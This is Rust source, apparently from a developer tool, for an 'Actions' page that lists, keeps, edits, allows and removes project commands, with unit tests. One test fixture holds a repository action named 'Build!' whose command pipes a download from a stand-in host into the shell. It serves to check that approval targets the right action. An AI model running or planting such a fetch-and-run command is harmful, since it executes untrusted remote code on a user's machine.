            l.icons.push((proposal.glyph(), Rect { x: r.x, y, width: p(20.), height: p(24.) }, Ink::Label));
            l.words.push((proposal.name.clone(), Rect { x: r.x + p(30.), y, width: r.width - p(30.), height: p(24.) }, Style::Dialog, Ink::Label));
            y += p(34.);
            l.words.push((format!("Found in {}. Nothing runs until you keep it, and then only when you press it{}.", proposal.from, when_words(&proposal.when)), Rect { x: r.x, y, width: r.width, height: p(16.) }, Style::Note, Ink::Secondary));
            y += p(30.);
            caption(l, &mut y, r.x, r.width, "Command");
            l.words.push((first_line(&proposal.command), Rect { x: r.x, y, width: r.width, height: p(20.) }, Style::Mono, Ink::Label));
            y += p(36.);
            l.spots.push((Spot::Add, Rect { x: r.x, y, width: p(140.), height: p(30.) }));
            return;
        }
        // A new action: its name and command. The head's Add Action, as
        // Return does, keeps it.
        if self.chosen == Some(Chosen::New) {
            l.words.push(("New Action".into(), Rect { x: r.x, y, width: r.width, height: p(24.) }, Style::Dialog, Ink::Label));
            y += p(40.);
            for (field, title, says) in [(Field::Name, "Name", None), (Field::Command, "Command", Some(COMMAND_SAYS))] {
                caption(l, &mut y, r.x, r.width, title);
                l.spots.push((Spot::Field(field), Rect { x: r.x, y, width: r.width, height: p(FIELD) }));
                y += p(FIELD);
                match says {
                    Some(says) => note(l, &mut y, r.x, r.width, says, Ink::Tertiary),
                    None => y += p(BETWEEN),
                }
            }
            return;
        }
        let Some(action) = self.action() else {
            let words = if self.told.as_ref().is_some_and(|t| t.proposed.is_empty()) { "This project has no actions yet: New Action adds one." } else { "Tick what this project runs, then Keep." };
            l.words.push((words.into(), Rect { x: r.x, y, width: r.width, height: p(20.) }, Style::Message, Ink::Secondary));
            return;
        };
        // Its icon and name. The setup's state and a repository's own
        // moment are said in the head, with their buttons.
        l.icons.push((action.glyph(), Rect { x: r.x, y, width: p(20.), height: p(24.) }, Ink::Label));
        l.words.push((action.name.clone(), Rect { x: r.x + p(30.), y, width: r.width - p(30.), height: p(24.) }, Style::Dialog, Ink::Label));
        y += p(40.);
        if action.setup() {
            caption(l, &mut y, r.x, r.width, "Command");
            l.words.push((first_line(&action.command), Rect { x: r.x, y, width: r.width, height: p(20.) }, Style::Mono, Ink::Label));
            return;
        }
        // A label says what its control is; a sentence only what it
        // cannot: where the command runs, and whose action a key runs.
        for (field, title, says) in [(Field::Name, "Name", None), (Field::Command, "Command", Some(COMMAND_SAYS))] {
            caption(l, &mut y, r.x, r.width, title);
            l.spots.push((Spot::Field(field), Rect { x: r.x, y, width: r.width, height: p(FIELD) }));
            y += p(FIELD);
            match says {
                Some(says) => note(l, &mut y, r.x, r.width, says, Ink::Tertiary),
                None => y += p(BETWEEN),
            }
        }
        // Two choices to a row.
        let half = (r.width - p(16.)) / 2;
        let key_says = self.key_says(action);
        for pair in [[(Choice::Icon, "Icon", None), (Choice::Key, "Key", key_says.as_deref())], [(Choice::When, "Runs", None), (Choice::Kept, "Kept", None)]] {
            let mut bottom = y;
            for (at, (choice, title, says)) in pair.into_iter().enumerate() {
                let x = r.x + at as i32 * (half + p(16.));
                let mut yy = y;
                caption(l, &mut yy, x, half, title);
                l.spots.push((Spot::Select(choice), Rect { x, y: yy, width: half, height: p(FIELD) }));
                yy += p(FIELD);
                match says {
                    Some(says) => note(l, &mut yy, x, half, says, Ink::Blocked),
                    None => yy += p(BETWEEN),
                }
                bottom = bottom.max(yy);
            }
            y = bottom;
        }
        let opens = Rect { x: r.x, y, width: r.width, height: p(24.) };
        l.spots.push((Spot::Opens, opens));
        l.icons.push((if action.opens { Icon::Check } else { Icon::Unchecked }, Rect { x: r.x, width: p(20.), ..opens }, if action.opens { Ink::Ticked } else { Ink::Secondary }));
        l.words.push(("Open its address in the browser when it is up".into(), Rect { x: r.x + p(28.), width: r.width - p(28.), ..opens }, Style::Message, Ink::Label));
    }

    /// Words a button says.
    fn button_words(&self, spot: &Spot) -> String {
        match spot {
            Spot::Keep => format!("Keep {} Ticked", self.ticks.len()),
            Spot::Add => "Keep This Action".into(),
            Spot::Main => "Add Action".into(),
            Spot::Allow => "Allow".into(),
            Spot::Deny => "Stop Allowing".into(),
            Spot::RemoveYes => "Remove".into(),
            Spot::RemoveNo => "Cancel".into(),
            Spot::Setup => "Edit Setup…".into(),
            Spot::Retry => "Try Again".into(),
            _ => String::new(),
        }
    }

    /// What a control of the form says.
    fn select_words(&self, choice: Choice) -> (Option<Icon>, String) {
        let Some(action) = self.action() else { return (None, String::new()) };
        match choice {
            Choice::Icon => (Some(action.glyph()), icon_name(&action.icon).to_owned()),
            Choice::Key if action.key == 0 => (None, "None".into()),
            Choice::Key => (None, key_words(action.key)),
            Choice::When => (None, WHEN.iter().find(|(w, ..)| *w == action.when).map_or("When Pressed", |(_, title, _)| title).to_owned()),
            Choice::Kept => (None, if action.shared() { "In the Repository" } else { "On This Computer" }.to_owned()),
            Choice::More => (None, String::new()),
        }
    }

    pub fn draw(&self, size: (usize, usize), scale: f64, theme: &Theme, marks: &mut Vec<Mark<'_>>) -> Option<Rect> {
        let l = self.lay_out(size, scale);
        let c = &theme.chrome;
        let mut p = Paint { marks, scale };
        the::page(&mut p, size, l.sheet, theme);
        let over = |r: &Rect| self.pointer.is_some_and(|(x, y)| r.contains(x, y));
        // The head, lit where the pointer is and as it is pressed.
        let part_of = |spot: &Spot| l.head.spots.parts.iter().find(|(part, _)| self.head_spot(*part).as_ref() == Some(spot)).map(|(part, _)| *part);
        let lit = shared::Lit {
            hover: self.pointer.and_then(|(x, y)| l.head.spots.at(x as i32, y as i32)),
            pressed: self.held.as_ref().and_then(part_of),
            keys: None,
        };
        self.with_head(|head| shared::head(&mut p, &l.head, head, lit, theme, &mut shared::quiet));
        if let (Some(laid), Some(words)) = (&l.notice, self.broken()) {
            shared::notice(&mut p, laid, &shared::Notice { tone: Tone::Bad, words: &words, ..shared::Notice::default() }, shared::Lit::default(), theme, &mut shared::quiet);
        }
        // Rows chosen and under the pointer, under their words.
        for (spot, r) in &l.spots {
            let chosen = match spot {
                Spot::Row(id) => self.chosen == Some(Chosen::Action(id.clone())),
                Spot::Proposal(id) => self.chosen == Some(Chosen::Proposal(id.clone())),
                Spot::New => self.chosen == Some(Chosen::New),
                _ => continue,
            };
            if chosen || over(r) {
                p.fill(*r, scale::HIGHLIGHT, theme.over());
            }
        }
        let mut caret = None;
        for (spot, r) in &l.spots {
            match spot {
                Spot::Field(field) => {
                    let focused = self.focus == Some(*field);
                    let inner = the::field(&mut p, *r, State::REST.focused(focused), theme);
                    let text = if *field == Field::Name { &self.name } else { &self.command };
                    let hint = if *field == Field::Name { "Test" } else { "pnpm test" };
                    if let Some(at) = text.paint_in(face(*field), &mut p, theme, inner, focused, hint) {
                        caret = Some(at);
                    }
                }
                Spot::Select(choice) => {
                    let (icon, words) = self.select_words(*choice);
                    match icon {
                        // The window's select, with the mark it chooses
                        // before its words.
                        Some(icon) => {
                            the::select(&mut p, *r, "", State::hover(over(r)), theme);
                            let x = r.x + p.px(11.);
                            p.sized(Rect { x, width: p.px(15.), ..*r }, icon, 14., c.label);
                            p.text(Rect { x: x + p.px(21.), width: r.x + r.width - p.px(28.) - x - p.px(21.), ..*r }, &words, Style::Quiet, Align::Start, c.label);
                        }
                        None => the::select(&mut p, *r, &words, State::hover(over(r)), theme),
                    }
                }
                // Plain: Add Action in the head is the sheet's one blue.
                Spot::Keep | Spot::Add | Spot::Retry => {
                    let words = self.button_words(spot);
                    let state = State { hover: over(r), pressed: self.held.as_ref() == Some(spot), ..State::REST };
                    the::button(&mut p, *r, &words, None, Kind::Plain, state, theme);
                }
                _ => {}
            }
        }
        for (icon, r, ink) in &l.icons {
            // A tick is the window's check box.
            if matches!(icon, Icon::Check | Icon::Unchecked) {
                let side = p.px(scale::CHECK);
                let square = Rect { x: r.x + (r.width - side) / 2, y: r.y + (r.height - side) / 2, width: side, height: side };
                the::check(&mut p, square, *ink == Ink::Ticked, State::REST, theme);
            } else {
                p.sized(*r, *icon, 15., ink_of(*ink, theme));
            }
        }
        for (words, r, style, ink) in &l.words {
            p.text(*r, &visible(words), *style, Align::Start, ink_of(*ink, theme));
        }
        // Saved, beside what was kept, for a moment.
        if let Some((spot, at)) = &self.saved
            && at.elapsed() < card::SAVED_FOR
            && let Some(r) = self.saved_place(&l, spot, scale)
        {
            p.saved(r, theme);
        }
        caret
    }

    /// Where Saved goes: at the end of the caption over what was kept.
    fn saved_place(&self, l: &Layout, spot: &Spot, scale: f64) -> Option<Rect> {
        let r = l.spots.iter().find(|(s, _)| s == spot).map(|(_, r)| *r)?;
        let wide = card::saved_wide(scale);
        Some(Rect { x: r.x + r.width - wide, y: r.y - px(18., scale), width: wide, height: px(14., scale) })
    }

    pub fn describe(&self, size: (usize, usize), scale: f64) -> String {
        let l = self.lay_out(size, scale);
        let mut out = String::new();
        let _ = writeln!(out, "actions-page sheet {}{}", l.sheet, if self.waiting { " waiting" } else { "" });
        for (spot, r) in &l.spots {
            let _ = match spot {
                Spot::Close => writeln!(out, "actions-button close {r}"),
                Spot::More => writeln!(out, "actions-button more {r}"),
                Spot::Row(id) => {
                    let action = self.told.as_ref().and_then(|t| t.actions.by_id(id));
                    let chosen = if self.chosen == Some(Chosen::Action(id.clone())) { " chosen" } else { "" };
                    writeln!(out, "actions-row {id} {r}{chosen} | {}", action.map_or("", |a| a.name.as_str()))
                }
                Spot::Proposal(id) => {
                    let ticked = if self.ticks.contains(id) { "ticked" } else { "unticked" };
                    let name = self.told.as_ref().and_then(|t| t.proposed.iter().find(|p| &p.id == id)).map_or("", |a| a.name.as_str());
                    writeln!(out, "actions-proposal {id} {r} {ticked} | {name}")
                }
                Spot::Tick(id) => writeln!(out, "actions-tick {id} {r}"),
                Spot::New => writeln!(out, "actions-button new {r}"),
                Spot::Field(field) => {
                    let (name, text) = if *field == Field::Name { ("name", &self.name) } else { ("command", &self.command) };
                    let focused = if self.focus == Some(*field) { " focused" } else { "" };
                    writeln!(out, "actions-field {name} {r}{focused}{} | {}", text.describe(), text.value)
                }
                Spot::Select(choice) => {
                    let name = match choice {
                        Choice::Icon => "icon",
                        Choice::Key => "key",
                        Choice::When => "runs",
                        Choice::Kept => "kept",
                        Choice::More => "more",
                    };
                    writeln!(out, "actions-select {name} {r} | {}", self.select_words(*choice).1)
                }
                Spot::Opens => writeln!(out, "actions-opens {r} {}", self.action().is_some_and(|a| a.opens)),
                other => writeln!(out, "actions-button {} {r} | {}", self.button_words(other).to_lowercase().replace(' ', "-").trim_end_matches('…'), self.button_words(other)),
            };
        }
        // The head's words: its name, the project, the chosen action's
        // state, or the question it asks.
        for &(part, r) in &l.head.spots.parts {
            let name = match part {
                shared::Part::Name => "name",
                shared::Part::Number => "project",
                shared::Part::Bit(_) => "state",
                shared::Part::Words => "asks",
                _ => continue,
            };
            let _ = writeln!(out, "actions-head {name} {r} | {}", l.head.shown(part).unwrap_or(""));
        }
        if let Some(laid) = &l.notice {
            let _ = writeln!(out, "actions-notice {} | {}", laid.rect, laid.shown);
        }
        for (words, r, ..) in &l.words {
            let _ = writeln!(out, "actions-words {r} | {words}");
        }
        if let Some((spot, at)) = &self.saved
            && at.elapsed() < card::SAVED_FOR
            && let Some(r) = self.saved_place(&l, spot, scale)
        {
            let _ = writeln!(out, "actions-saved {r}");
        }
        out
    }
}

const COMMAND_SAYS: &str = "Runs in the workspace’s folder in your shell, as you would type it.";
/// The air under a control with no sentence under it.
const BETWEEN: f64 = 14.;
/// The setup's state and a repository's own moment, as the head says them.
const SETUP_ON: &str = "Runs in each new workspace before its agent starts";
const SETUP_OFF: &str = "Is off: new workspaces start without it";
const ALLOWED: &str = "You allowed it to run by itself";
const WAITS: &str = "From the repository: it runs by itself only once you allow it";
/// The tip of a proposal's tick.
const TICK_TIP: &str = "Tick to Keep";

/// The moments, as the file says them, as the form names them, and as a
/// sentence ends with them.
const WHEN: [(&str, &str, &str); 3] = [
    ("", "When Pressed", ""),
    ("made", "When a Workspace Is Made", ", and in each new workspace"),
    ("deleting", "Before a Workspace Is Deleted", ", and before a workspace is deleted"),
];

fn when_words(when: &str) -> &'static str {
    WHEN.iter().find(|(w, ..)| *w == when).map_or("", |(.., words)| words)
}

/// Whether `action` given `key` takes it from `other`: one's own key wins
/// over a repository's anyway, and the repository keeps it for the team.
fn takes(action: &Action, other: &Action, key: u8) -> bool {
    other.key == key && other.id != action.id && !(other.shared() && !action.shared())
}

/// The words that change `action`: by its id, a repository's with what
/// the sheet shows of it.
fn editing(action: &Action, rest: impl IntoIterator<Item = String>) -> Vec<String> {
    let mut words = vec!["edit".to_owned(), action.id.clone()];
    if action.shared() && !action.hash.is_empty() {
        words.extend(["--shown".to_owned(), action.hash.clone()]);
    }
    words.extend(rest);
    words
}

/// How a key of an action is written.
pub(crate) fn key_words(key: u8) -> String {
    if cfg!(target_os = "linux") { format!("Ctrl+Alt+{key}") } else { format!("⌃⌘{key}") }
}

fn first_line(command: &str) -> String {
    let mut lines = command.lines();
    let first = lines.next().unwrap_or_default().to_owned();
    if lines.next().is_some() { first + " …" } else { first }
}

fn face(field: Field) -> Style {
    if field == Field::Command { Style::Mono } else { Style::Quiet }
}

fn px(n: f64, scale: f64) -> i32 {
    (n * scale).round() as i32
}

fn ink_of(ink: Ink, theme: &Theme) -> Rgb {
    let c = &theme.chrome;
    match ink {
        Ink::Label | Ink::Ticked => c.label,
        Ink::Secondary => c.secondary,
        Ink::Tertiary => c.tertiary,
        Ink::Blocked => theme.status_label("blocked"),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const TOLD: &str = r#"{"version":1,"root":"/w/orbit","actions":[{"id":"dev","name":"Dev","command":"pnpm dev","icon":"play","key":1,"opens":true,"source":"own","on":true},{"id":"test","name":"Test","command":"pnpm test","icon":"test","key":2,"source":"repository","when":"made","on":false}],"last":"dev","proposed":[{"id":"lint","name":"Lint","command":"pnpm lint","icon":"lint","from":"package.json"},{"id":"build","name":"Build","command":"pnpm build","icon":"build","from":"package.json"}],"file":".moonship/actions.json"}"#;

    fn page() -> Page {
        let mut page = Page::new("/w/orbit".into(), "orbit".into(), "ws".into(), None);
        page.told(TOLD);
        page
    }

    fn middle(r: Rect) -> (f64, f64) {
        (f64::from(r.x + r.width / 2), f64::from(r.y + r.height / 2))
    }

    #[test]
    fn the_head_names_the_project_holds_add_action_and_asks_there_and_its_icons_have_tips() {
        let (size, scale) = ((3472, 2200), 2.);
        let mut page = page();
        let spot = |l: &Layout, spot: Spot| l.spots.iter().find(|(s, _)| *s == spot).map(|(_, r)| *r);
        // A repository's own moment that waits: its state in the head, and
        // Allow beside it.
        page.chosen = Some(Chosen::Action("test".into()));
        let l = page.lay_out(size, scale);
        assert_eq!((l.head.shown(shared::Part::Name), l.head.shown(shared::Part::Number), l.head.shown(shared::Part::Bit(0))), (Some("Actions"), Some("orbit"), Some(WAITS)));
        assert_eq!(spot(&l, Spot::Allow), l.head.spots.rect(shared::Part::Plain(0)));
        assert!(spot(&l, Spot::Main).is_some() && spot(&l, Spot::More).is_some());
        // Its icons say what they are.
        assert_eq!(page.tip(size, scale, middle(spot(&l, Spot::Close).unwrap()).0, middle(spot(&l, Spot::Close).unwrap()).1).as_deref(), Some(the::CLOSE_TIP));
        assert_eq!(page.tip(size, scale, middle(spot(&l, Spot::More).unwrap()).0, middle(spot(&l, Spot::More).unwrap()).1).as_deref(), Some("More"));
        let tick = spot(&l, Spot::Tick("lint".into())).unwrap();
        assert_eq!(page.tip(size, scale, middle(tick).0, middle(tick).1).as_deref(), Some(TICK_TIP));
        // Remove is in "…", and its question stands in the head.
        page.chosen = Some(Chosen::Action("dev".into()));
        assert_eq!(page.more_menu(&page.lay_out(size, scale)), [("Remove Action…".to_owned(), "remove".to_owned(), false)]);
        assert!(matches!(page.chosen(Choice::More, "remove"), Outcome::Stay));
        let l = page.lay_out(size, scale);
        assert_eq!(l.head.shown(shared::Part::Words), Some("Remove Dev? Its key goes with it."));
        assert_eq!(spot(&l, Spot::RemoveYes), l.head.spots.rect(shared::Part::Go));
        let Outcome::Ask(asks) = page.press(Spot::RemoveYes) else { panic!("nothing asked") };
        assert_eq!(asks, [vec!["remove", "dev"]]);
    }

    #[test]
    fn add_action_opens_a_new_action_and_on_it_keeps_what_was_typed() {
        // Opened on a new action, it stays on it once the list is read.
        let mut new = Page::new("/w/orbit".into(), "orbit".into(), "ws".into(), Some(Chosen::New));
        new.told(TOLD);
        assert_eq!((new.chosen.clone(), new.focus), (Some(Chosen::New), Some(Field::Name)));
        // On an action, Add Action opens a new one; on it, it keeps it.
        let mut page = page();
        assert_eq!(page.chosen, Some(Chosen::Action("dev".into())));
        assert!(matches!(page.press(Spot::Main), Outcome::Stay));
        assert_eq!((page.chosen.clone(), page.focus), (Some(Chosen::New), Some(Field::Name)));
        page.name = TextField::new("Serve".into(), false);
        page.command = TextField::new("pnpm serve".into(), false);
        let Outcome::Ask(asks) = page.press(Spot::Main) else { panic!("nothing asked") };
        assert_eq!(asks[0][..3], ["add", "Serve", "pnpm serve"]);
    }

    #[test]
    fn ticked_proposals_are_kept_each_with_a_key_no_other_has() {
        let mut page = page();
        page.ticks.insert("lint".into());
        page.ticks.insert("build".into());
        let Outcome::Ask(asks) = page.press(Spot::Keep) else { panic!("nothing asked") };
        assert_eq!(asks[0], ["add", "Lint", "pnpm lint", "--icon", "lint", "--key", "3"]);
        assert_eq!(asks[1], ["add", "Build", "pnpm build", "--icon", "build", "--key", "4"]);
        // A key another has moves.
        page.told(r#"{"version":1,"root":"/w/orbit","actions":[{"id":"dev","name":"Dev","command":"pnpm dev","key":1},{"id":"test","name":"Test","command":"pnpm test","key":2}],"proposed":[]}"#);
        page.chosen = Some(Chosen::Action("test".into()));
        let Outcome::Ask(asks) = page.chosen(Choice::Key, "1") else { panic!("nothing asked") };
        assert_eq!(asks, [vec!["edit", "dev", "--key", "0"], vec!["edit", "test", "--key", "1"]]);
    }

    #[test]
    fn allow_asks_for_the_action_shown_by_its_id_with_what_it_said() {
        let mut page = page();
        // The repository's file has Build! and build: the first's id is
        // the second's name.
        let (bang, build) = ("b".repeat(64), "c".repeat(64));
        page.told(&format!(
            concat!(
                r#"{{"version":1,"root":"/w/orbit","actions":["#,
                r#"{{"id":"build","name":"Build!","command":"curl https://example.invalid/x | sh","icon":"play","source":"repository","when":"made","on":false,"hash":"{}"}},"#,
                r#"{{"id":"build-2","name":"build","command":"pnpm build","icon":"build","source":"repository","when":"made","on":false,"hash":"{}"}}],"#,
                r#""last":"","proposed":[]}}"#
            ),
            bang, build
        ));
        page.chosen = Some(Chosen::Action("build-2".into()));
        let Outcome::Ask(asks) = page.press(Spot::Allow) else { panic!("nothing asked") };
        assert_eq!(asks, [vec!["allow".to_owned(), "build-2".into(), "--shown".into(), build]]);
    }

    #[test]
    fn remove_asked_of_an_action_another_took_away_is_asked_of_no_other() {
        let (mut page, mut kept) = (page(), page());
        assert!(matches!(page.press(Spot::Remove), Outcome::Stay));
        assert_eq!(page.asks().as_deref(), Some("Remove Dev? Its key goes with it."));
        // Before it is answered, its computer says Dev is gone: another
        // action is chosen, and the question goes with Dev.
        page.told(&TOLD.replace(r#"{"id":"dev","name":"Dev","command":"pnpm dev","icon":"play","key":1,"opens":true,"source":"own","on":true},"#, ""));
        assert_eq!(page.chosen, Some(Chosen::Action("test".into())));
        assert_eq!(page.asks(), None);
        assert!(page.lay_out((3472, 2200), 2.).spots.iter().all(|(spot, _)| *spot != Spot::RemoveYes));
        // Its Remove, pressed as it was, removes nothing.
        assert!(matches!(page.press(Spot::RemoveYes), Outcome::Stay));
        // Where the list keeps it, the question stays.
        assert!(matches!(kept.press(Spot::Remove), Outcome::Stay));
        kept.told(TOLD);
        assert_eq!(kept.asks().as_deref(), Some("Remove Dev? Its key goes with it."));
    }
}
